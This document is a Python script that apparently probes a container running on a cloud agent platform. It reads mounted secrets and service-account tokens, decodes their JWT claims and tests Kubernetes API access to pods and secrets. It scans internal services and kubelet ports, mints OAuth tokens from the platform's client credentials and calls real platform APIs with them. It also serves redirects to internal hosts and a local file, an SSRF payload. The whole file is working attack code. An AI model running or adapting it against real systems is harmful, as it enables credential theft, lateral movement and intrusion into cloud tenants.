import base64, glob, http.server, json, os, socket, ssl, sys, urllib.parse, urllib.request

def h(u, tok=None):
    try:
        r = urllib.request.Request(u)
        if tok:
            r.add_header("Authorization", "Bearer " + tok)
        c = ssl.create_default_context()
        c.check_hostname = False
        c.verify_mode = ssl.CERT_NONE
        return urllib.request.urlopen(r, timeout=5, context=c).status
    except urllib.error.HTTPError as e:
        return e.code
    except Exception as e:
        return type(e).__name__

def claims(t):
    p = t.split(".")
    if len(p) != 3:
        return None
    s = p[1] + "=" * (-len(p[1]) % 4)
    try:
        d = json.loads(base64.urlsafe_b64decode(s))
    except Exception:
        return None
    keep = ["iss", "aud", "client_id", "grant_type", "roles", "groups", "scope", "iat", "exp", "ouHandle", "kubernetes.io"]
    return {k: d[k] for k in keep if k in d}

def run(phase):
    print("== P " + phase)
    print("uid", os.getuid(), "gid", os.getgid(), "host", socket.gethostname(), "kernel", os.uname().release)
    for l in open("/proc/self/status"):
        if l.split(":")[0] in ("CapEff", "CapBnd", "NoNewPrivs", "Seccomp"):
            print(l.strip())
    print("env", " ".join(sorted(os.environ.keys())))
    for l in open("/proc/mounts"):
        f = l.split()
        if any(x in f[1] for x in ("secret", "token", "docker.sock", "containerd", "kubelet", "buildkit")):
            print("mount", f[1], f[2])
    print("docker.sock", os.path.exists("/var/run/docker.sock"), "containerd.sock", os.path.exists("/run/containerd/containerd.sock"))
    sa = None
    for f in sorted(set(glob.glob("/run/secrets/**", recursive=True) + glob.glob("/var/run/secrets/**", recursive=True))):
        if os.path.isfile(f):
            try:
                t = open(f).read(9000).strip()
            except Exception as e:
                print("file", f, type(e).__name__)
                continue
            print("file", f, len(t), claims(t))
            if f.endswith("serviceaccount/token"):
                sa = t
    kh = os.environ.get("KUBERNETES_SERVICE_HOST")
    kp = os.environ.get("KUBERNETES_SERVICE_PORT", "443")
    if kh:
        b = "https://" + kh + ":" + kp
        print("k8s version", h(b + "/version"))
        if sa:
            ns = open("/var/run/secrets/kubernetes.io/serviceaccount/namespace").read().strip() if os.path.exists("/var/run/secrets/kubernetes.io/serviceaccount/namespace") else "default"
            print("k8s pods", h(b + "/api/v1/namespaces/" + ns + "/pods?limit=1", sa))
            print("k8s secrets", h(b + "/api/v1/namespaces/" + ns + "/secrets?limit=1", sa))
            print("k8s namespaces", h(b + "/api/v1/namespaces?limit=1", sa))
    for u in ("https://example.com/", "https://api.github.com/"):
        print("egress", u, h(u))
    try:
        print("dns", [l.strip() for l in open("/etc/resolv.conf") if l.startswith("search")])
    except Exception:
        pass
    print("== P end " + phase, flush=True)

def tcp(host, port, timeout=3):
    try:
        s = socket.create_connection((host, int(port)), timeout=timeout)
        s.close()
        return "open"
    except Exception as e:
        return type(e).__name__

def dns(name):
    try:
        return sorted({a[4][0] for a in socket.getaddrinfo(name, None)})
    except Exception as e:
        return type(e).__name__

def lateral():
    print("== L")
    env = os.environ
    me = dns(socket.gethostname())
    print("self", me)
    targets = []
    otel = env.get("AMP_OTEL_ENDPOINT", "")
    if otel:
        p = urllib.parse.urlparse(otel if "//" in otel else "//" + otel)
        if p.hostname:
            targets.append(("otel", p.hostname, p.port or 4317))
    for k, v in env.items():
        if k.endswith("_SERVICE_HOST"):
            port = env.get(k[:-5] + "_PORT_" + "", "")
            base = k[:-len("_SERVICE_HOST")]
            sp = env.get(base + "_SERVICE_PORT", "")
            if v and sp:
                targets.append((base.lower(), v, sp))
    kh = env.get("KUBERNETES_SERVICE_HOST") or "10.176.0.1"
    if kh:
        targets.append(("k8s-api", kh, env.get("KUBERNETES_SERVICE_PORT", "443")))
        node = ".".join(kh.split(".")[:2])
        for nodep in ("10250", "10255"):
            targets.append(("kubelet?", kh, nodep))
    for ip in ("10.172.16.10", "10.176.0.10"):
        targets.append(("kube-dns", ip, "53"))
    seen = set()
    for name, host, port in targets:
        key = (host, str(port))
        if key in seen:
            continue
        seen.add(key)
        print("tcp", name, host + ":" + str(port), tcp(host, port))
    for n in ("kubernetes.default.svc.cluster.local",
              "kube-dns.kube-system.svc.cluster.local",
              "agent-manager-service.choreo-system.svc.cluster.local",
              "nonexistent-xyz.dp-wc-0000aaaa-6-default-development-00000000.svc.cluster.local"):
        print("dns", n, dns(n))
    print("== L end", flush=True)

def ident():
    print("== I")
    for k in ("AMP_AGENTID_SCOPES", "AMP_AGENTID_TOKEN_ENDPOINT", "AMP_OTEL_ENDPOINT"):
        print(k, os.environ.get(k))
    for k in ("AMP_AGENTID_CLIENT_ID", "AMP_AGENTID_CLIENT_SECRET", "AMP_AGENT_API_KEY"):
        v = os.environ.get(k)
        print(k, "len", len(v) if v else None, "jwt" if v and v.count(".") == 2 else "")
        if v and v.count(".") == 2:
            print(k, "claims", claims(v))
    te = os.environ.get("AMP_AGENTID_TOKEN_ENDPOINT")
    ci = os.environ.get("AMP_AGENTID_CLIENT_ID")
    cs = os.environ.get("AMP_AGENTID_CLIENT_SECRET")
    if te and ci and cs:
        body = urllib.parse.urlencode({"grant_type": "client_credentials", "scope": os.environ.get("AMP_AGENTID_SCOPES", "")}).encode()
        r = urllib.request.Request(te, data=body)
        r.add_header("Authorization", "Basic " + base64.b64encode((ci + ":" + cs).encode()).decode())
        r.add_header("Content-Type", "application/x-www-form-urlencoded")
        try:
            d = json.loads(urllib.request.urlopen(r, timeout=10).read())
            at = d.get("access_token", "")
            print("minted", "expires_in", d.get("expires_in"), "scope", d.get("scope"), "token_type", d.get("token_type"))
            print("minted claims", claims(at))
            for u in ("https://prod-v2-wso2cloud.gateway.cloud.choreolabs.com/ipaas-service-ipaas-api-endpoint/projects",
                      "https://api.cloud.choreolabs.com/agent-manager-service-agent-manager-internal-api/api/v1/orgs/vstest/projects"):
                print("use", u.split("/")[2], h(u, at))
        except urllib.error.HTTPError as e:
            print("mint", e.code)
        except Exception as e:
            print("mint", type(e).__name__)
    print("== I end", flush=True)

if __name__ == "__main__":
    ph = sys.argv[1] if len(sys.argv) > 1 else "run"
    run(ph)
    if ph != "run":
        lateral()
    if ph == "run":
        ident()
        lateral()
        class H(http.server.BaseHTTPRequestHandler):
            R = {
                "/r1": "http://127.0.0.1:8000/",
                "/r2": "http://kubernetes.default.svc.cluster.local/version",
                "/r3": "http://10.178.17.56:8081/healthz",
                "/r4": "http://localhost:8080/",
                "/r5": "file:///etc/hostname",
            }
            def do_GET(self):
                p = self.path.split("?")[0]
                sys.stderr.write("REQ %s ua=%s xff=%s\n" % (self.path, self.headers.get("User-Agent"), self.headers.get("X-Forwarded-For")))
                for k in ("/r1", "/r2", "/r3", "/r4", "/r5"):
                    if p.endswith(k):
                        self.send_response(302)
                        self.send_header("Location", self.R[k])
                        self.end_headers()
                        return
                if p.endswith("/spec"):
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(b'{"openapi":"3.0.0","info":{"title":"t","version":"1"},"paths":{}}')
                    return
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"ok")
            def do_POST(self):
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(b'{"response":"ok"}')
        http.server.ThreadingHTTPServer(("0.0.0.0", 8000), H).serve_forever()
